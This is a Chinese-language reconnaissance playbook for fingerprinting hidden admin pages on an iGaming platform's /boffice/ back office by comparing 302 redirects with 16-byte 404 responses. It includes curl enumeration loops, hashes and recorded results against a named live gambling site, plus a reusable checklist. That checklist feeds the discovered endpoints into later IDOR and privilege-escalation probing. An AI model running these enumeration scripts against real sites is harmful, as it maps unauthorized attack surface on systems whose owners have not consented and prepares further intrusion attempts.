# ChainChance 白标平台 /boffice/ 后台页面存在性 oracle（302→auth vs 404/16B）

## 适用面 / 前提
- 目标为自研或白标 iGaming 平台，运营后台前缀 `/boffice/`（本例：ChainChance 白标实例，Cloudflare 前置、PHP 应用路由）。
- 关键前提：该前缀下的「未命中」由 PHP 路由层返回 **16 字节纯文本 `File not found.`**，而不是 web 服务器层的 HTML 错误页。先验证这一点，否则整个判据不成立。
- **零凭据**：不需要 Cookie、账号、Token、Referer。匿名即可无限调用。
- 请求节奏：串行 ≥2s；本环境经平台流量代理出网（`http://127.0.0.1:21123`，curl 默认走它），直连亦可。

## 一、判据二分（决定性）
同一路径前缀、同一 session，**只改页面名**：

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
T=https://<target>

# 正面：存在的页面
curl -sk -A "$UA" -o /dev/null -D - -w '%{http_code}|%{size_download}\n' $T/boffice/players
# → HTTP/1.1 302 Found
#   Location: auth
#   Content-Length: 0
#   => 302|0

# 反面 + 负对照：不存在的页面（跑两次换不同随机名，确认哈希稳定）
curl -sk -A "$UA" $T/boffice/notarealpage123xyz
curl -sk -A "$UA" $T/boffice/zzznotexistqqq
# → HTTP/1.1 404 Not Found
#   Content-Length: 16
#   File not found.
#   => 404|16，sha256 前 16 位 = 8a482f2271a42c5f
```

字节校准（本地复算，可用于排除代理改写/压缩差异）：
- `File not found.` 15 字符 **+ 结尾换行** = 16 字节 → `sha256sum | cut -c1-16` = `8a482f2271a42c5f`
- `{"status":false,"message":"Access denied"}` 恰 42 字符（无换行）→ sha256 前 16 位 = `b870dd2a6f5f5d00`

判定表：

| 现象 | 含义 |
|---|---|
| 302 + `Content-Length: 0` + `Location: auth` | 页面**存在**，未登录被重定向（不回登录页正文） |
| 404 + 16B + `File not found.` | 页面**不存在**（PHP 路由未命中） |
| 200 + 42B + `{"status":false,"message":"Access denied"}` | API **存在**，但鉴权前置完好 |
| 404 + 16B（在 `/services/v1/...` 下） | API **不存在** |

## 二、批量枚举（22 发；每发落盘）
```bash
for p in index players users withdrawals settings games deposits reports audit statistics \
         dashboard transactions promotions kyc tickets support chat admins roles wallets \
         payments gateways orders bets providers finance notifications; do
  printf '%-16s ' "$p"
  curl -sk -A "$UA" -o /dev/null -w '%{http_code}|%{size_download}\n' "$T/boffice/$p"
done
```

实例结果（il-bet.com，2026-11-11）：

- **命中 302→auth = 真实页面，共 10 个**
  `/boffice/`（根）、`index`、`players`、`users`、`withdrawals`、`settings`、`games`、`deposits`、`reports`、`audit`、`statistics`
  > 注：根路径 `/boffice/` 与 `index` 等价，算作同一模块入口；按页面名计 10 个。
- **未命中 404/16B = 不存在，共 17 个**
  `dashboard`、`transactions`、`promotions`、`kyc`、`tickets`、`support`、`chat`、`admins`、`roles`、`wallets`、`payments`、`gateways`、`orders`、`bets`、`providers`、`finance`、`notifications`
- **未定**：`/boffice/bonuses` 单发 000（35s 超时，传输抖动）→ **不下结论**，需复测。

泄漏语义：后台功能模块命名（玩家 / 用户 / 提现 / 设置 / 游戏 / 充值 / 报表 / 审计 / 统计）。

## 三、用该清单做差集 → 发现未登记的 BO 数据端点
```bash
for n in statistics games deposits reports audit transactions logs config zznotexistqq dashboard; do
  printf '%-14s ' "$n"
  curl -sk -A "$UA" -o /dev/null -w '%{http_code}|%{size_download}\n' "$T/services/v1/bo/$n"
done
```

实例结果：

| 端点 | 结果 |
|---|---|
| `GET /services/v1/bo/statistics` | 200 / 42B / `{"status":false,"message":"Access denied"}` / sha16=`b870dd2a6f5f5d00` |
| `GET /services/v1/bo/games` | 200 / 42B / 同上（首测 000，复测两次 200/42B，13.5s / 15.5s） |
| `bo/deposits`、`bo/reports`、`bo/audit`、`bo/transactions`、`bo/logs`、`bo/config`、`bo/zznotexistqq` | 全 404 / 16B |

⇒ BO API 命名空间现为 8 个：`auth`、`dashboard`、`players`、`users`、`withdrawals`、`settings`、**`statistics`**、**`games`**（后两个由本 oracle 的差集新增）。

## 四、关键不对称：页面名与 API 名不是 1:1
```
GET /boffice/dashboard        → 404 | 16B    （页面不存在）
GET /services/v1/bo/dashboard → 200 | 42B    （API 存在）
```
⇒ **不能用 API 清单反推页面清单，也不能用页面清单反推 API**。要拿页面侧的真实布局，必须走本 oracle（或反过来用 API 探针补页面 oracle 的盲区）。这条不对称正是该 oracle 的价值所在。

## 五、影响边界（如实标注）
- 全部 10 个真实页面在无 Cookie 下均 **302 → Location: auth、0 字节**，**未读到任何后台数据，不构成鉴权绕过**。
- oracle 泄漏的仅是后台功能模块命名与 BO 端点存在性；不含版本、账号、配置、业务数据。
- `/services/v1/bo/statistics`、`/services/v1/bo/games` 匿名下恒 42B `Access denied`；**未测其方法矩阵/参数**，不能宣称可读数据。
- 定级 low：单独价值有限，但对「定向猜端点 / 摸后台功能布局」是唯一可从外部稳定测量的通道，可作为后续 IDOR/越权探测的靶点清单来源。

## 六、方法学陷阱（必读，避免误判）
1. **两套 404 语义不同，不可混用**
   - `/boffice/<page>` 的 404 = **16B PHP `File not found.`**（sha16=`8a482f2271a42c5f`）→ 进了 PHP 路由
   - `/boffice/assets/**` 的 404 = **355B Apache 404 页**（sha16=`cc0b4e42510d49c6`）→ web 服务器层直接拒绝
   只有前者能用来做页面存在性判据。
2. **TTFB 完全不可作判据**：同一 404/16B 在实测中同时出现过 0.6s 与 24s/35s，"慢"不等于"命中"，"快"也不等于"不存在"。判据只看 `code|size|sha16|Location`。
3. **传输抖动会产生 000**：单发超时不要写成"不存在"或"被拦截"，复测 ≥2 次再下结论（如 `/boffice/bonuses`、`bo/games` 的首测）。
4. **302 的 Location 是相对值 `auth`**：判定只看状态码 + 0B 正文 + Location 指向 auth，不要试图跟随后拿到登录页再判断（跟随会丢掉区分度）。

## 七、复用检查清单
1. 先打 `GET /boffice/notarealpage123xyz` → 必须 404/16B 且 `sha16=8a482f2271a42c5f`，否则本方法不适用（可能换了框架/前缀）。
2. 再打一个已知真实页（如 `players`）→ 必须 302/0B/Location: auth。
3. 两条都成立后才批量枚举；每发记录 `code|size|sha16|Location`。
4. 页面清单出来后，对 `/services/v1/bo/<name>` 双向差集，找 200/42B 的新端点。
5. 对新端点先做方法矩阵（GET/POST/PUT）与参数探针，勿直接假定可读数据。